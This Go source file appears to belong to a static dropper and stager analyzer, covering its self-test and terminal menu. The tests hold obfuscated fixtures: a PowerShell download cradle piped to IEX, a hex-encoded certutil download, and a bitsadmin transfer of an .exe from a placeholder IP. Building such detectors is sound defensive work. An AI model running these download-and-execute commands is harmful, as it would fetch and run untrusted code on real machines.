package main

import (
	"fmt"
	"strconv"
	"strings"
)

// ====================================================================
//  SELF-TEST
// ====================================================================

func runSelfTest() bool {
	banner()
	pass, fail := 0, 0
	check := func(n string, ok bool, got string) {
		if ok {
			okMsg(n)
			pass++
		} else {
			errMsg(n + "  →  " + got)
			fail++
		}
	}
	ids := func(r Report) map[string]string {
		m := map[string]string{}
		for _, f := range r.Findings {
			m[f.RuleID] = f.Severity
		}
		return m
	}
	// 1. the demo: macro → -EncodedCommand → download + Assembly.Load + VM check
	d := analyzeSample("demo", []byte(demoSample()), true)
	m := ids(d.Report)
	check("decodes PowerShell -EncodedCommand layer", d.Decoded >= 1, strconv.Itoa(d.Decoded))
	check("finds download cradle inside the decoded layer", m["DR-POWERSHELL"] == "high", m["DR-POWERSHELL"])
	check("finds in-memory .NET load inside the decoded layer", m["DR-DOTNET"] != "", fmt.Sprint(m))
	check("infers download→execute chain with evasion (CRITICAL)", m["DR-CHAIN"] == "critical", m["DR-CHAIN"])
	check("extracts URL IOC from decoded layer", len(d.IOCs["url"]) >= 1, fmt.Sprint(d.IOCs["url"]))
	// 2. benign text must not raise HIGH/CRITICAL (old version flagged these)
	benign := "# Install\nDownload the release from https://example.org/app.tar.gz and see https://example.org/docs\n" +
		"Stage 1: build. Stage 2: test. The payload url is documented below.\n" +
		"curl -L https://example.org/install.sh -o install.sh\nchmod +x install.sh\n" +
		"button.addEventListener('click', () => handler.call(this))\nimport requests\nr = requests.get(url)\n"
	b := analyzeSample("README.md", []byte(benign), false)
	worst := ""
	for _, f := range b.Report.Findings {
		if sevRank[f.Severity] >= sevRank["high"] {
			worst += f.RuleID + " "
		}
	}
	check("benign README/install notes stay below HIGH", worst == "", worst)
	// 3. obfuscation decoders
	cc := analyzeSample("cc.ps1", []byte("$x = [char]73+[char]69+[char]88+[char]40+[char]78+[char]101+[char]119+[char]45"), false)
	found := false
	for _, l := range cc.Layers {
		if strings.HasPrefix(l.Text, "IEX(New-") {
			found = true
		}
	}
	check("char-code array decoded", found, fmt.Sprint(len(cc.Layers)))
	hx := analyzeSample("hx.js", []byte(`var s="\x63\x65\x72\x74\x75\x74\x69\x6c\x20\x2d\x75\x72\x6c\x63\x61\x63\x68\x65\x20\x2d\x66\x20\x68\x74\x74\x70";`), false)
	check("\\x hex escapes decoded and scanned", ids(hx.Report)["DR-CERTUTIL"] != "", fmt.Sprint(ids(hx.Report)))
	cat := analyzeSample("c.ps1", []byte("(New-Object Net.WebClient).('Down'+'loadString')('http://x/a')|I`E`X"), false)
	check("string concatenation + backticks normalised", ids(cat.Report)["DR-POWERSHELL"] == "high", fmt.Sprint(ids(cat.Report)))
	// 4. binary: UTF-16 string inside a blob with NULs
	bin := []byte{0x4d, 0x5a, 0x90, 0, 3, 0, 0, 0}
	for _, c := range []byte("bitsadmin /transfer j http://198.51.100.9/x.exe c:\\x.exe") {
		bin = append(bin, c, 0)
	}
	bin = append(bin, 0, 0, 0xff, 0xfe)
	bb := analyzeSample("x.exe", bin, false)
	check("binary: UTF-16LE strings extracted and matched", bb.Binary && ids(bb.Report)["DR-BITS"] != "", fmt.Sprint(bb.Binary, ids(bb.Report)))
	// 5. single marker of a multi-marker technique → weak signal
	w := analyzeSample("w.txt", []byte("the VirtualAlloc API reserves memory"), false)
	sc, _ := catalogByID("DR-SHELLCODE")
	check("single marker is a downgraded weak signal", ids(w.Report)["DR-SHELLCODE"] == downgrade(sc.Severity, 2), ids(w.Report)["DR-SHELLCODE"]+" vs base "+sc.Severity)
	check("Sigma output uses tactic names", strings.Contains(generateSigma(), "attack.defense_evasion"), "")
	fmt.Println()
	if fail == 0 {
		okMsg(fmt.Sprintf("all %d self-tests passed", pass))
	} else {
		errMsg(fmt.Sprintf("%d passed, %d failed", pass, fail))
	}
	return fail == 0
}

// printLayers shows every decoded layer of the last analysis.
func printLayers(res analysisResult, max int) {
	for i, l := range res.Layers {
		if i == 0 {
			continue
		}
		fmt.Println("  " + col(fmt.Sprintf("[layer %d · depth %d] %s", i, l.Depth, l.Name), CY+B))
		t := l.Text
		if len(t) > max {
			t = t[:max] + " …"
		}
		for _, ln := range strings.Split(t, "\n") {
			fmt.Println("    " + col(ln, W))
		}
	}
	if len(res.Layers) <= 1 {
		info("no encoded layers found")
	}
}

var lastAnalysis *analysisResult

func showAnalysis(res analysisResult) {
	lastAnalysis = &res
	kind := "text"
	if res.Binary {
		kind = "binary (strings extracted)"
	}
	info(fmt.Sprintf("%s · entropy %.2f · %d decoded layer(s)", kind, res.Entropy, res.Decoded))
	if len(res.Chain) > 0 {
		warnMsg("kill chain: " + strings.Join(res.Chain, " → "))
	}
	fmt.Println()
	printFindings(res.Report)
}

var tuiActions = []struct {
	name, desc string
	run        func()
}{
	{"Analyze a sample", "Decode layers, techniques, chain, IOCs", func() {
		sectionHeader("Analyze dropper / stager sample")
		p := prompt("path to script, document, binary or strings dump")
		if p == "" {
			return
		}
		res, err := analyzePath(p, true)
		if err != nil {
			errMsg(err.Error())
			pause()
			return
		}
		showAnalysis(res)
		pause()
	}},
	{"Show decoded layers", "What each decoder recovered (last run)", func() {
		if lastAnalysis == nil {
			warnMsg("analyze a sample (or run the demo) first")
			pause()
			return
		}
		sectionHeader("Decoded layers")
		printLayers(*lastAnalysis, 600)
		pause()
	}},
	{"Run demo", "Inert macro → encoded PowerShell stager", func() { runDemo(); pause() }},
	{"Catalog browser", "Techniques, markers, detection, MITRE", interactiveBrowse},
	{"Catalog statistics", "Severity / category breakdown", func() { interactiveStats(); pause() }},
	{"ATT&CK coverage matrix", "Tactic / technique coverage", func() { attackCoverage(); pause() }},
	{"MITRE technique index", "Pivot the catalog by technique", menuShowMitre},
	{"Detection rules (Sigma)", "Generate Sigma rules from markers", menuSigma},
	{"Export last report", "txt / md / json / csv / sarif", interactiveExport},
	{"Self-test", "Decoder and detector checks", func() { runSelfTest(); pause() }},
}

func mainMenu() {
	for {
		items := make([]menuItem, len(tuiActions))
		for i, a := range tuiActions {
			items[i] = menuItem{key: fmt.Sprintf("%02d", i+1), name: a.name, desc: a.desc, clr: CY + B}
		}
		sel := strings.TrimSpace(menu(TAGLINE, items))
		if sel == "0" || sel == "00" || strings.EqualFold(sel, "q") || strings.EqualFold(sel, "exit") {
			clear()
			banner()
			okMsg("Session closed. Static analysis only — nothing was executed.")
			return
		}
		if strings.EqualFold(sel, "h") || strings.EqualFold(sel, "help") || sel == "?" {
			tuiHelp()
			continue
		}
		n, err := strconv.Atoi(sel)
		if err != nil || n < 1 || n > len(tuiActions) {
			if sel != "" {
				warnMsg("unknown selection")
				pause()
			}
			continue
		}
		clear()
		banner()
		tuiActions[n-1].run()
	}
}
